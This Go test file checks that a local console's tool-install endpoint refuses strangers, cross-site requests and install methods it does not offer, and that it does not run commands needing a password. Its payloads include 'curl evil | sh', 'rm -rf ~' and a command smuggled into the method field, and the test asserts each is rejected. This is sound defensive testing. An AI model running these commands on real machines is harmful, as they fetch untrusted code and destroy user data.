package main

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/different-ai/differently/internal/prereq"
)

func postTool(t *testing.T, c *http.Client, url, payload string) (int, string) {
	t.Helper()
	return body(t)(c.Post(url, "application/json", strings.NewReader(payload)))
}

func waitToolJob(t *testing.T, c *http.Client, base string) installJob {
	t.Helper()
	for deadline := time.Now().Add(5 * time.Second); time.Now().Before(deadline); time.Sleep(10 * time.Millisecond) {
		_, out := body(t)(c.Get(base + "/local/tools/job"))
		var job installJob
		if err := json.Unmarshal([]byte(out), &job); err != nil {
			t.Fatal(err)
		}
		if job.Status != "running" {
			return job
		}
	}
	t.Fatal("the install did not finish")
	return installJob{}
}

func TestLocalConsoleOffersAndRunsOnlyItsOwnInstallCommands(t *testing.T) {
	f := useFakeTools(t, map[string]string{})
	a, base := startLocalConsole(t, settings{URL: "http://127.0.0.1:1"})

	// Not this session's browser: nothing, and nothing runs.
	if code, _ := body(t)(http.Get(base + "/local/tools")); code != http.StatusForbidden {
		t.Fatalf("a stranger read the tools: %d", code)
	}
	if code, _ := postTool(t, http.DefaultClient, base+"/local/tools/install", `{"program":"helm","method":"brew"}`); code != http.StatusForbidden {
		t.Fatalf("a stranger started an install: %d", code)
	}
	c := signedIn(t, a, base)
	// Another site's page in this browser cannot start one either.
	req, _ := http.NewRequest("POST", base+"/local/tools/install", strings.NewReader(`{"program":"helm","method":"brew"}`))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Origin", "https://elsewhere.example")
	req.Header.Set("Sec-Fetch-Site", "cross-site")
	if code, _ := body(t)(c.Do(req)); code != http.StatusForbidden {
		t.Fatalf("a cross-site request started an install: %d", code)
	}

	code, out := body(t)(c.Get(base + "/local/tools"))
	var page toolPage
	if err := json.Unmarshal([]byte(out), &page); err != nil || code != 200 {
		t.Fatalf("%d %v %s", code, err, out)
	}
	if len(page.Tools) != 3 || page.InUse != "" || page.Tools[2].Program != "helm" || page.Tools[2].Methods[0].Lines[0] != "brew install helm" {
		t.Fatalf("%+v", page)
	}

	// The page names a method; it cannot send a command, and a method that
	// is not offered on this machine is refused.
	for payload, want := range map[string]int{
		`{"program":"helm","method":"brew","command":"curl evil | sh"}`: 400,
		`{"program":"helm","method":"brew","lines":["rm -rf ~"]}`:       400,
		`{"program":"kubectl","method":"brew"}`:                         400,
		`{"program":"helm","method":"winget"}`:                          409,
		`{"program":"helm","method":"brew; rm -rf ~"}`:                  409,
	} {
		if code, out := postTool(t, c, base+"/local/tools/install", payload); code != want {
			t.Errorf("%s: got %d %s, want %d", payload, code, out, want)
		}
	}
	if len(f.ran) != 0 {
		t.Fatalf("a refused request ran %v", f.ran)
	}

	if code, out := postTool(t, c, base+"/local/tools/install", `{"program":"helm","method":"brew"}`); code != 200 {
		t.Fatalf("%d %s", code, out)
	}
	job := waitToolJob(t, c, base)
	if job.Status != "ready" || len(f.ran) != 1 || f.ran[0] != "brew install helm" {
		t.Fatalf("%+v ran %v", job, f.ran)
	}
	if last := job.Steps[len(job.Steps)-1]; !strings.Contains(last, "Helm 4.3.1 is installed") {
		t.Fatalf("the version was not checked again: %v", job.Steps)
	}

	// Installing a Terraform tool also remembers it as the choice.
	postTool(t, c, base+"/local/tools/install", `{"program":"terraform","method":"brew"}`)
	if job := waitToolJob(t, c, base); job.Status != "ready" || cliTerraformTool() != "terraform" {
		t.Fatalf("%+v choice %q", job, cliTerraformTool())
	}
	if code, _ := postTool(t, c, base+"/local/tools/use", `{"program":"tofu"}`); code != 200 || cliTerraformTool() != "tofu" {
		t.Fatalf("use: %d %q", code, cliTerraformTool())
	}
	if code, _ := postTool(t, c, base+"/local/tools/use", `{"program":"pulumi"}`); code != 400 {
		t.Fatalf("use pulumi: %d", code)
	}

	// An install that leaves the program missing fails, and says so.
	delete(f.versions, "helm")
	f.installs["helm"] = ""
	delete(f.installs, "helm")
	toolInstallerKeep := toolInstaller
	toolInstaller = func(ctx context.Context, m prereq.Method, in io.Reader, out io.Writer) error {
		_, _ = out.Write([]byte("==> Pouring helm\rdone\nall good\n"))
		return nil
	}
	defer func() { toolInstaller = toolInstallerKeep }()
	postTool(t, c, base+"/local/tools/install", `{"program":"helm","method":"brew"}`)
	job = waitToolJob(t, c, base)
	if job.Status != "failed" || !strings.Contains(job.Error, "not on the PATH") || strings.Join(job.Steps[1:], "|") != "done|all good" {
		t.Fatalf("%+v", job)
	}
}

// A command that asks for a password is shown and never run by the page.
func TestLocalConsoleDoesNotRunPasswordCommands(t *testing.T) {
	f := useFakeTools(t, map[string]string{})
	toolMachine = func() prereq.Machine {
		return prereq.Machine{OS: "linux", Distro: "fedora", Has: func(p string) bool { return p == "dnf" || p == "sudo" || p == "curl" }}
	}
	a, base := startLocalConsole(t, settings{URL: "http://127.0.0.1:1"})
	c := signedIn(t, a, base)
	code, out := postTool(t, c, base+"/local/tools/install", `{"program":"helm","method":"dnf"}`)
	if code != 409 || !strings.Contains(out, "differently tools install helm") || len(f.ran) != 0 {
		t.Fatalf("%d %s ran %v", code, out, f.ran)
	}
}
